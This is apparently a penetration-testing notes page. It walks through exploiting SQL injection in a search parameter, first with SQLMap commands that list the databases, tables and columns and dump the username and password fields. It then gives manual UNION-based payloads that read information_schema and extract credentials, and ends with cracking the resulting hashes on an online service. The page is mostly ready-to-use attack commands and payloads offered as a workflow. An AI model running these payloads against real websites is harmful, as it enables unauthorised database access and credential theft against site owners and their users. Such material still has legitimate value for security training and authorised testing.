---
description: >-
  SQL injection exploitation workflow combining SQLMap automation with manual validation and database extraction.
icon: database
tags:
  - sqlmap
  - sql-injection
  - manual-testing
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
---

# SQL Injection with SQLMap and Manual Testing

{% hint style="info" %}
An **SQL injection** is a security vulnerability in web applications that occurs when malicious SQL queries are inserted into input fields to manipulate an underlying database. This allows an attacker to access, modify or filter unauthorized data. Tools such as SQLMap automate this process by identifying and exploiting such vulnerabilities, performing SQL injections in an automated manner. Alternatively, attackers can also perform SQL injection attacks manually by directly manipulating entries to gain unauthorized access to the database.
{% endhint %}

## Automated SQL injection (SQLMap)

1. Let's intercept a search request with Burp Suite:

<figure><img src="../../../.gitbook/assets/Pasted image 20230819193936.png" alt=""><figcaption></figcaption></figure>

2. Let's save this request in a file that we will call **request.req**:

<figure><img src="../../../.gitbook/assets/Pasted image 20230819194318.png" alt="" width="563"><figcaption></figcaption></figure>

3. The file contains the following **contents**:

<figure><img src="../../../.gitbook/assets/Pasted image 20230819194522.png" alt="" width="563"><figcaption></figcaption></figure>

4. With the **SQLMap** tool, let's run the following command to see if this website is **vulnerable** to an **SQL attack**:

```bash
sqlmap -r request.req  -p searchitem --batch  
```

<figure><img src="../../../.gitbook/assets/Pasted image 20230819194927.png" alt=""><figcaption></figcaption></figure>

5. With this command, let's list all the **databases**:

```bash
sqlmap -r request.req  -p searchitem --batch --dbs
```

<figure><img src="../../../.gitbook/assets/Pasted image 20230819195305.png" alt="" width="563"><figcaption></figcaption></figure>

6. With this command, let's list all the **tables** of a specific database:

```bash
sqlmap -r request.req  -p searchitem --batch -D "database_name" --tables
```

<figure><img src="../../../.gitbook/assets/Pasted image 20230819195522.png" alt="" width="563"><figcaption></figcaption></figure>

7. With this command, let's list all the **columns** of a specific table:

```bash
sqlmap -r request.req  -p searchitem --batch -T "table_name" --columns
```

<figure><img src="../../../.gitbook/assets/Pasted image 20230819195705.png" alt=""><figcaption></figcaption></figure>

8. With this command, let's visualize the **contents** of the columns:

```bash
sqlmap -r request.req  -p searchitem --batch -T users -C username,password --dump
```

_If the tool finds encrypted passwords, it automatically decrypts them_:

<figure><img src="../../../.gitbook/assets/Pasted image 20230819200103.png" alt="" width="563"><figcaption></figcaption></figure>

***

## Manual SQL injection

1. Let's intercept a search request with Burp Suite:

<figure><img src="../../../.gitbook/assets/Pasted image 20230819193936.png" alt=""><figcaption></figcaption></figure>

2. Send this request to **Repeater**:
3. In the **searchitem** search field, add this:

```bash
test' order by 100-- -
```

4. The web server tells us that there are **not as many columns**:

<figure><img src="../../../.gitbook/assets/Pasted image 20230819200544.png" alt="" width="563"><figcaption></figcaption></figure>

5. Let's try **until there is nothing left** (in this case, there are 5 columns):

<figure><img src="../../../.gitbook/assets/Pasted image 20230819201307.png" alt="" width="563"><figcaption></figcaption></figure>

6. We now know that there **are 5 columns**, now with the **union** function, we will **visualize** them:

```arduino
test' union select 1,2,3,4,5-- -
```

<figure><img src="../../../.gitbook/assets/Pasted image 20230819201707.png" alt="" width="563"><figcaption></figcaption></figure>

* In case of **changing the name** of the 3rd column, for example "test", it **will also change**:

<figure><img src="../../../.gitbook/assets/Pasted image 20230819201910.png" alt="" width="563"><figcaption></figcaption></figure>

7. This means that if we introduce the **database()** or **user()** function, the **database name** or the **user name running the database** will be displayed:

<figure><img src="../../../.gitbook/assets/Pasted image 20230819202027.png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/Pasted image 20230819202215.png" alt="" width="563"><figcaption></figcaption></figure>

**BELOW IS THE PROCEDURE FOR MANUAL LIST:**

1. Let's list all the **databases**:

```bash
test' union select 1,2,schema_name,4,5 from information_schema.schemata-- -
```

<figure><img src="../../../.gitbook/assets/Pasted image 20230819202507.png" alt=""><figcaption></figcaption></figure>

2. Let's list all **tables** of a specific database:

```rust
test' union select 1,2,table_name,4,5 from information_schema.tables where table_schema='database_name'-- -
```

<figure><img src="../../../.gitbook/assets/Pasted image 20230819203224.png" alt=""><figcaption></figcaption></figure>

3. Let's list all **columns** of a specific table:

```rust
test' union select 1,2,column_name,4,5 from information_schema.columns where table_schema='database_name' and table_name='table_name'-- -
```

<figure><img src="../../../.gitbook/assets/Pasted image 20230819203012.png" alt=""><figcaption></figcaption></figure>

4. Let's visualize the **contents of the username and password columns** (in this case, we use the "product name" and "product type" columns):

```arduino
test' union select 1,username,password,4,5 from users-- -
```

<figure><img src="../../../.gitbook/assets/Pasted image 20230819204021.png" alt=""><figcaption></figcaption></figure>

* Let's list the **contents of the username and password columns** again:

```scss
test' union select 1,2,group_concat(username,0x3a,password),4,5 from users-- -
```

<figure><img src="../../../.gitbook/assets/Pasted image 20230819203730.png" alt=""><figcaption></figcaption></figure>

5. **Let's copy the content** to the Pretty section of Burp Suite:

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/Pasted image 20230819204345.png" alt=""><figcaption></figcaption></figure></div>

6. Let's open the **Nvim** text editor and paste the copied text, then use this command to format it correctly: `:%s/,//r/g`
7. With this command, let's only keep the hashes and copy them to the **ClipBoart**: `cat data | awk '{print $2}' FS=":" | xclip -sel clip`

<figure><img src="../../../.gitbook/assets/Pasted image 20230819205327.png" alt="" width="563"><figcaption></figcaption></figure>

8. Finally, with the [Hashes.com](https://hashes.com/en/decrypt/hash) website, get the passwords in **plain text**:

<figure><img src="../../../.gitbook/assets/Pasted image 20230819205812.png" alt="" width="563"><figcaption></figcaption></figure>
